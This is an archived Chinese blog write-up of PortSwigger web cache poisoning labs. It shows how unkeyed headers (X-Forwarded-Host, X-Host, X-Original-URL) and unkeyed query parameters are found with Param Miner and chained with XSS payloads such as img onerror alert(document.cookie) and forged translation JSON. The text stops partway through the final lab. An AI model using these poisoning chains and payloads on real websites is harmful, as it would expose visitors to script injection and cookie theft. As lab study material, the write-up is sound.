---
title: v2ish1yan`s blog
author: v2ish1yan
blog_name: v2ish1yan | Personal Homepage
blog_url: https://v2ish1yan.github.io/
source_url: https://v2ish1yan.github.io/2024/03/01/web%E6%BC%8F%E6%B4%9E/OAuth%202.0%20%E8%AE%A4%E8%AF%81%E6%BC%8F%E6%B4%9E/web%E7%BC%93%E5%AD%98%E6%8A%95%E6%AF%92
published_at: '2024-03-01'
archived_at: '2027-01-01'
category: 01-web-security
tags:
- 缓存投毒
summary: Web缓存投毒靶场
license: 版权归原作者所有
content_hash: sha256:8745b659c2912bed0b81f71bc151941a2ffff90325692f1a688c9ecd7e41c1cd
---

> **原文标题**：v2ish1yan`s blog
> **作者 / 博客**：v2ish1yan（[v2ish1yan | Personal Homepage](https://v2ish1yan.github.io/)）
> **原文链接**：<https://v2ish1yan.github.io/2024/03/01/web%E6%BC%8F%E6%B4%9E/OAuth%202.0%20%E8%AE%A4%E8%AF%81%E6%BC%8F%E6%B4%9E/web%E7%BC%93%E5%AD%98%E6%8A%95%E6%AF%92>
> **发布日期**：2024-03-01 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

> 靶场地址:<https://portswigger.net/web-security/all-labs#web-cache-poisoning>

## 非缓存键标头的 Web 缓存中毒

> 该实验室容易受到[网络缓存中毒的影响](https://portswigger.net/web-security/web-cache-poisoning)，因为它以不安全的方式处理来自未加密标头的输入。毫无戒心的用户会定期访问该网站的主页。`alert(document.cookie)`要完成此实验，请使用在访问者浏览器中 执行的响应来毒害缓存。
>
> 提示：本实验支持`X-Forwarded-Host`标头。

首先使用bp插件param miner来查找缓存键

[![image-20231003210347230](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310032103328.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310032103328.png "image-20231003210347230")

发现`x-forwarded-host`会影响响应页面

[![image-20231003210245357](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310032102488.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310032102488.png "image-20231003210245357")

测试发现，访问带着这个头，会在请求的静态资源文件前面添加这个头的值

[![image-20231003210616603](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310032106730.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310032106730.png "image-20231003210616603")

然后再次访问，可以发现`X-Cache: hit`，则说明当前的响应来自缓存

[![image-20231003210731909](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310032107007.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310032107007.png "image-20231003210731909")

所以只需要让`x-forwarded-host`的值为攻击者的恶意地址，并存入缓存，就能劫持受害者在访问主页时候加载的静态资源

[![image-20231003212117191](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310032121265.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310032121265.png "image-20231003212117191")

[![image-20231003212109044](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310032121136.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310032121136.png "image-20231003212109044")

然后再次访问主页，可以发现就会弹窗

[![image-20231003212103866](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310032121939.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310032121939.png "image-20231003212103866")

## 使用非缓存键的 cookie 造成 Web 缓存中毒

> 该实验很容易受到[Web 缓存中毒的影响，](https://portswigger.net/web-security/web-cache-poisoning)因为 cookie 不包含在缓存密钥中。毫无戒心的用户会定期访问该网站的主页。`alert(1)`要完成此实验，请使用在访问者浏览器中 执行的响应来毒害缓存。

可以发现，响应页面里的值受请求的cookie的影响，且会被缓存

[![image-20231003212847112](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310032128203.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310032128203.png "image-20231003212847112")

[![image-20231003212947921](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310032129019.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310032129019.png "image-20231003212947921")

所以只需要构造一个xss即可，然后用intruder一直发包，直到被缓存

[![image-20231003213607171](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310032136257.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310032136257.png "image-20231003213607171")

[![image-20231003213556091](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310032135172.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310032135172.png "image-20231003213556091")

再访问页面会弹窗

## 具有多个标头的 Web 缓存中毒

> 此实验包含一个[Web 缓存中毒](https://portswigger.net/web-security/web-cache-poisoning)漏洞，仅当您使用多个标头来制作恶意请求时才可利用该漏洞。用户大约每分钟访问一次主页。`alert(document.cookie)`要完成此实验，请使用在访问者浏览器中 执行的响应来毒害缓存。

首先用parma miner来fuzz一下哪些标头会对返回包造成影响

可以发现，有两个标头会影响返回包

`x-forwarded-host`和`x-forwarded-scheme`

[![image-20231004215241681](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310042152843.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310042152843.png "image-20231004215241681")

然后可以发现，当`x-forwarded-scheme`有值的时候，响应包就会302跳转到`X-Forwarded-Host`指定的域名，并且会被缓存

[![image-20231004215330271](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310042153358.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310042153358.png "image-20231004215330271")

[![image-20231004215419749](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310042154847.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310042154847.png "image-20231004215419749")

发现，网页会请求静态资源文件

[![image-20231004215518026](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310042155119.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310042155119.png "image-20231004215518026")

我们只要把请求这个资源的路径进行缓存投毒，让受害者请求这个资源的时候，是请求的我构造的缓存，这样就能劫持受害者请求的静态资源，从而造成弹窗

我这里是把https取消掉才可以成功访问到exploit端的资源，但是后面测试，使用https也是可以的，不知道为什么

[![image-20231004220252851](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310042202924.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310042202924.png "image-20231004220252851")

[![image-20231004215808933](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310042158013.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310042158013.png "image-20231004215808933")

成功存入缓存，然后再访问主页，就会弹窗

[![image-20231004220219725](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310042202806.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310042202806.png "image-20231004220219725")

## 使用未知标头进行有针对性的 Web 缓存中毒

> 该实验室容易受到[网络缓存中毒的](https://portswigger.net/web-security/web-cache-poisoning)影响。受害者用户将查看您发布的任何评论。`alert(document.cookie)`要完成此实验，您需要使用在访问者浏览器中执行的响应来毒害缓存。但是，您还需要确保将响应提供给目标受害者所属的特定用户子集。

查看响应包可以知道，vary的值为`User-Agent`，`User-Agent`也就是服务器的缓存键

[![image-20231005191633511](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310051916680.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310051916680.png "image-20231005191633511")

然后使用`parma miner`来爆破是否存在隐藏标头

找到了两个

[![image-20231005192445143](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310051924233.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310051924233.png "image-20231005192445143")

然后可以看到，`x-host`标头会影响页面请求静态资源的url路径，而且需要有origin标头的时候，才会造成影响

[![image-20231005192913406](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310051929505.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310051929505.png "image-20231005192913406")

所以还是对静态资源文件的访问进行缓存投毒，因为受害者会查看评论，所以对文章页面进行投毒

[![image-20231005193449094](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310051934171.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310051934171.png "image-20231005193449094")

[![image-20231005193527473](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310051935567.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310051935567.png "image-20231005193527473")

但是在日志里看不到受害者的访问，原因就是我们缓存进去的User-agent和受害者的不一样，所以得通过其他方式来获得受害者的user-agent

在文章评论区可以发现，评论可以解析html，所以用img标签来获得受害者的user-agent头

[![image-20231005193926369](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310051939448.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310051939448.png "image-20231005193926369")

查看日志，可以得到受害者的user-agent

[![image-20231005194034307](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310051940394.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310051940394.png "image-20231005194034307")

然后用这个user-agent进行缓存投毒

[![image-20231005194108745](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310051941842.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310051941842.png "image-20231005194108745")

就可以让受害者访问当前页面的时候进行弹窗

[![image-20231005194158982](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310051941076.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310051941076.png "image-20231005194158982")

## Web 缓存中毒，通过具有严格可缓存性标准的缓存来利用 DOM 漏洞

> 该实验室包含一个基于 DOM 的漏洞，可被利用作为[Web 缓存中毒](https://portswigger.net/web-security/web-cache-poisoning)攻击的一部分。用户大约每分钟访问一次主页。请注意，本实验使用的缓存对于决定哪些响应可缓存有更严格的标准，因此您需要仔细研究缓存行为。
>
> `alert(document.cookie)`要解决该实验室问题，请使用在访问者浏览器中 执行的响应来毒害缓存。

点击一个商品页面，查看网络可以发现他其中的js文件会想一个url请求json数据，并进行dom操作

```js
function initGeoLocate(jsonUrl)
{
    fetch(jsonUrl)
        .then(r => r.json())
        .then(j => {
            let geoLocateContent = document.getElementById('shipping-info');

            let img = document.createElement("img");
            img.setAttribute("src", "/resources/images/localShipping.svg");
            geoLocateContent.appendChild(img)

            let div = document.createElement("div");
            div.innerHTML = 'Free shipping to ' + j.country;
            geoLocateContent.appendChild(div)
        });
}
```

[![image-20231005201011726](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310052010823.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310052010823.png "image-20231005201011726")

在网页源代码可以看到调用这个函数的地方

```js
<script>
    initGeoLocate('//' + data.host + '/resources/json/geolocate.json');
</script>
```

[![image-20231005201110474](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310052011538.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310052011538.png "image-20231005201110474")

data的值在这定义

[![image-20231005201151486](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310052011551.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310052011551.png "image-20231005201151486")

使用parma miner来查看是否有标头会对`data.host`的值造成影响

找到了`x-forwarded-host`

[![image-20231005201430316](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310052014406.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310052014406.png "image-20231005201430316")

发现这个确实会对host的值造成影，并且存入缓存

[![image-20231005201516803](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310052015911.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310052015911.png "image-20231005201516803")

[![image-20231005201547636](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310052015737.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310052015737.png "image-20231005201547636")

在插入输入的地方，只有`j.country`的值是我们可控的，使用下面的payload可以造成dom xss

```js
</div><img src=xxx onerror=alert(1)>X</div><div>
```

[![image-20231005203132096](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310052031131.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310052031131.png "image-20231005203132096")

然后对json格式的数据进行伪造

[![image-20231005203429968](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310052034043.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310052034043.png "image-20231005203429968")

进行缓存投毒

[![image-20231005203510712](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310052035802.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310052035802.png "image-20231005203510712")

如何这个时候直接访问页面的话，会发现cors错误

[![image-20231005203945614](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310052039683.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310052039683.png "image-20231005203945614")

因为是跨域请求资源，所以得配置一下cors

`Access-Control-Allow-Origin: *`

[![image-20231005204942069](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310052049146.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310052049146.png "image-20231005204942069")

再重新缓存投毒

[![image-20231005204208589](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310052042680.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310052042680.png "image-20231005204208589")

再次访问就会弹窗

为了让靶场的bot访问页面，我就是要intruder一直发一直缓存，直到bot访问页面造成弹窗

md，一直不能solved，不管了，反正我是成功了的

[![image-20231005210415342](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310052104444.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310052104444.png "image-20231005210415342")

## 结合 Web 缓存中毒漏洞

> 本实验容易受到[网络缓存中毒的](https://portswigger.net/web-security/web-cache-poisoning)影响，但前提是您构建了复杂的漏洞利用链。
>
> 用户大约每分钟访问一次主页，并且他们的语言设置为英语。`alert(document.cookie)`要完成此实验，请使用在访问者浏览器中 执行的响应来毒害缓存。

先用parma miner来查看哪些标头会对响应包产生影响

`x-forwarded-host`

[![image-20231007212326728](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310072124323.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310072124323.png "image-20231007212326728")

`x-forwarded-host`会影响`data.host`的值

[![image-20231007212439165](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310072124259.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310072124259.png "image-20231007212439165")

然后这里有函数调用了`data.host`的值

[![image-20231007212541657](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310072125758.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310072125758.png "image-20231007212541657")

函数文件为`/resources/js/translations.js`

```js
function initTranslations(jsonUrl)
{
    //获取cookie里键为lang的值，并返回lang的值
    const lang = document.cookie.split(';')
        .map(c => c.trim().split('='))
        .filter(p => p[0] === 'lang')
        .map(p => p[1])
        .find(() => true);

    //遍历字典dict，并判断当前元素的innerHTML属性是否与字典的键（即k）相等，如果相等就将当前元素的innerHTML属性设置为字典的对应值。否则，遍历当前元素的子节点对每个子节点递归调用translate函数
    const translate = (dict, el) => {
        for (const k in dict) {
            if (el.innerHTML === k) {
                el.innerHTML = dict[k];
            } else {
                el.childNodes.forEach(el_ => translate(dict, el_));
            }
        }
    }

    //通过fetch api从jsonUrl地址获取json格式的数据
    //并从当前页面获取id为lang-select的元素，此为一个下拉选择框元素
    //如果获取到对应元素，则遍历json格式的数据j的键名，并从中提取name的值
    //创建一个名为option的元素，并设置其value属性的值为code的值，此code即遍历json格式的数据j的键名
    //设置option元素的文本内容为当前键的name属性值
    //将创建的option元素添加为下拉选择框的子元素
    //如果当前键的值与变量lang的值相等，则将下拉选择框选中项设置为当前添加的选项
    fetch(jsonUrl)
        .then(r => r.json())
        .then(j => {
            const select = document.getElementById('lang-select');
            if (select) {
                for (const code in j) {
                    const name = j[code].name;
                    const el = document.createElement("option");
                    el.setAttribute("value", code);
                    el.innerText = name;
                    select.appendChild(el);
                    if (code === lang) {
                        select.selectedIndex = select.childElementCount - 1;
                    }
                }
            }

        //如果lang存在于JSON数据对象中，并且不是en，并且j[lang].translations存在，那么将执行translate函数来翻译maincontainer元素的文本内容。
            lang in j && lang.toLowerCase() !== 'en' && j[lang].translations && translate(j[lang].translations, document.getElementsByClassName('maincontainer')[0]);
        });
}
```

他原本请求的json数据如下

[![image-20231008104718766](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310081047891.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310081047891.png "image-20231008104718766")

然后我们通过缓存投毒可控的地方为

[![image-20231008105032617](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310081050656.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310081050656.png "image-20231008105032617")

控制innerHTML即可控制网页源码

[![image-20231008105055249](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310081050318.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310081050318.png "image-20231008105055249")

总结来说，就是通过翻译，可以把对应的英文字符串替换为其他语言的

如果翻译为中文

[![image-20231008105759051](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310081057178.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310081057178.png "image-20231008105759051")

将`view details`替换为`查看详细`

[![image-20231008105827868](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310081058999.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310081058999.png "image-20231008105827868")

所以只要控制这里，将其替换为xss payload，即可进行攻击

exploit-server配置如下:

因为是跨域的，所以需要设置cors

`Access-Control-Allow-Origin: *`

[![image-20231008111411140](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310081114214.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310081114214.png "image-20231008111411140")

```json
{
    "en": {
        "name": "English",
        "translations": {
            "Return to list": "Volver a la lista",
            "View details": "<img src=x onerror=alert(document.cookie)>",
            "Description:": "Descripcin:"
        }
    },
    "es": {
        "name": "espa",
        "translations": {
            "Return to list": "123",
            "View details": "<img src=x onerror=alert(document.cookie)>",
            "Description:": "Descripcin:"
        }
}
}
```

首先测试一下使用其他语言能否弹窗

投毒

[![image-20231008111329943](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310081113040.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310081113040.png "image-20231008111329943")

[![image-20231008111314694](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310081113788.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310081113788.png "image-20231008111314694")

发现使用其他语言是会弹窗的。

但是这里有个问题，只有cookie里lang的值不为en的时候才会执行他的翻译函数，而受害者又偏偏是使用的英语。

在通过下拉框选择语言的时候，可以发现会请求`https://0ab500b90310aed680d96c3b002b0080.web-security-academy.net/setlang/es?`

[![image-20231008112208309](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310081122381.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310081122381.png "image-20231008112208309")

然后通过这个来设置cookie里lang的值

[![image-20231008112917795](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310081129887.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310081129887.png "image-20231008112917795")

但是无法进行缓存，因为他有`Set-Cookie`返回头

但是可以发现主页有使用反斜杠作为路径分割的，服务器会通过重定向来将他们规范为正斜杠

[![image-20231008113023557](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310081130658.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310081130658.png "image-20231008113023557")

类似于这样

[![image-20231008144816740](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310081448855.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310081448855.png "image-20231008144816740")

这样就不会有`Set-Cookie`而且会存入缓存

我之前忽视了一个标头`x-original-url`，这个自定义标头可以控制访问的路径，且会存入缓存，一般用来绕过访问控制

[![image-20231008145450391](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310081454482.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310081454482.png "image-20231008145450391")

当正常访问`/?a=123`的时候就会读取缓存的内容

[![image-20231008150048401](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310081500486.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310081500486.png "image-20231008150048401")

如果我们设置值为`/setlang/es`，那么就会返回正常访问`/setlang/es`的响应

[![image-20231008145533604](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310081455694.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310081455694.png "image-20231008145533604")

结合上面说的，通过反斜杠使服务器通过302跳转来规范为正斜杠的操作，让访问`/setlang/es`的响应没有`Set-Cookie`头，从而成功缓存

所以设置为`X-Original-Url: /setlang\es`

[![image-20231008150107575](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310081501661.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310081501661.png "image-20231008150107575")

这样一来，只要我们将主页进行缓存投毒，就可以强制让任何用户使用es翻译，从而进行弹窗

先给访问json数据的url进行投毒

[![image-20231008150911112](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310081509207.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310081509207.png "image-20231008150911112")

再使用`X-Original-URL: /setlang\es`给`/`投毒

[![image-20231008150943764](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310081509858.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310081509858.png "image-20231008150943764")

然后访问主页，就会自动切换为es并进行dom xss

[![image-20231008151028699](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310081510859.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310081510859.png "image-20231008151028699")

## 通过非缓存键的查询字符串造成 Web 缓存中毒

> 该实验很容易受到[Web 缓存中毒的影响，](https://portswigger.net/web-security/web-cache-poisoning)因为查询字符串不被视为缓存键。用户经常使用 Chrome 访问该网站的主页。
>
> `alert(1)`要解决该实验室问题，请使用在受害者浏览器中 执行的响应来毒害主页。

输入任意查询字符可以发现任然是获取的缓存，可以说明查询字符串不是缓存键

[![image-20231014211039977](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310142116026.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310142116026.png "image-20231014211039977")

方便测试，我们需要找到一个缓存破坏器

我通过遍历headers的方式可以发现这个都可以用来作为缓存破坏器

[![image-20231014211903294](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310142119374.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310142119374.png "image-20231014211903294")

我就使用`Origin`了

可以发现，查询字符串的内容会对页面造成影响

[![image-20231014213054575](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310142130673.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310142130673.png "image-20231014213054575")

如果是在link标签里直接xss的话，用户就只有通过按组合键才能触发

> - 在 Windows 上：`ALT+SHIFT+X`
> - 在 MacOS 上：`CTRL+ALT+X`
> - 在 Linux 上：`Alt+X`

[![image-20231014214137915](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310142141005.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310142141005.png "image-20231014214137915")

[![image-20231014214130147](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310142141238.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310142141238.png "image-20231014214130147")

但是可以逃逸出link标签

[![image-20231014214439069](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310142144175.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310142144175.png "image-20231014214439069")

[![image-20231014214452344](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310142144432.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310142144432.png "image-20231014214452344")

把origin删除后，在进行投毒，就能让受害者弹窗

[![image-20231014214539231](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310142145340.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310142145340.png "image-20231014214539231")

[![image-20231014214551177](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310142145270.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310142145270.png "image-20231014214551177")

## 通过非缓存键的查询参数造成 Web 缓存中毒

> 此实验容易受到[Web 缓存中毒的影响，](https://portswigger.net/web-security/web-cache-poisoning)因为它从缓存密钥中排除了某个参数。用户经常使用 Chrome 访问该网站的主页。
>
> `alert(1)`要解决该实验室问题，请使用在受害者浏览器中 执行的响应来毒害缓存。

首先用param miner猜测一下查询参数名

找到一个`utm_content`

[![image-20231015211153054](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310152111143.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310152111143.png "image-20231015211153054")

带上这个参数访问，可以发现返回的是缓存内容，所以说明这个参数名不是缓存键

[![image-20231015211343191](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310152113282.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310152113282.png "image-20231015211343191")

但是如果是其他参数的话，就是缓存键了

[![image-20231015211405194](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310152114292.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310152114292.png "image-20231015211405194")

利用非缓存键的参数名进行缓存投毒

`/?utm_content=%27/><script>alert(1)</script><link+href=%27`

[![image-20231015211655628](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310152116722.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310152116722.png "image-20231015211655628")

然后访问主页就会造成弹窗

[![image-20231015211718969](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310152117062.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310152117062.png "image-20231015211718969")

## 隐藏参数

> 此实验容易受到[Web 缓存中毒的影响，](https://portswigger.net/web-security/web-cache-poisoning)因为它从缓存密钥中排除了某个参数。缓存和后端的参数解析也不一致。用户经常使用 Chrome 访问该网站的主页。
>
> `alert(1)`要解决该实验室问题，请使用参数隐藏技术，通过在受害者浏览器中 执行的响应来毒害缓存。

首先可以看到，查询字符串以及参数都在缓存键内

[![image-20231021164902908](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310211649053.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310211649053.png "image-20231021164902908")

[![image-20231021164914590](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310211649699.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310211649699.png "image-20231021164914590")

但是可能会有utm参数不在缓存键内，从而当做我们的缓存破坏器

【utm参数就是用来分析推广数据的】

用param miner来找此参数名，emmmm，没扫到，直接试试`utm_content`，发现确实不是缓存键(dog

[![image-20231021170413898](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310211704004.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310211704004.png "image-20231021170413898")

而且能被缓存

[![image-20231021174420436](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310211744529.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310211744529.png "image-20231021174420436")

但是如果直接尝试利用这个参数进行缓存投毒造成xss的话，他会报错

[![image-20231021174341351](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310211743454.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310211743454.png "image-20231021174341351")

带上`utm_content`参数后，再用parma miner检测一下隐藏参数，前提是知道这个网站是用Ruby on Rails 框架搭建的

[![image-20231021174523177](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310211745269.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310211745269.png "image-20231021174523177")

扫到了参数隐藏

[![image-20231021174955790](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310211749891.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310211749891.png "image-20231021174955790")

[![image-20231021175513997](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310211755095.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310211755095.png "image-20231021175513997")

如何理解这里是存在隐藏参数？

首先看使用utm_content参数去访问一个页面的响应

[![image-20231021175710061](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310211757157.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310211757157.png "image-20231021175710061")

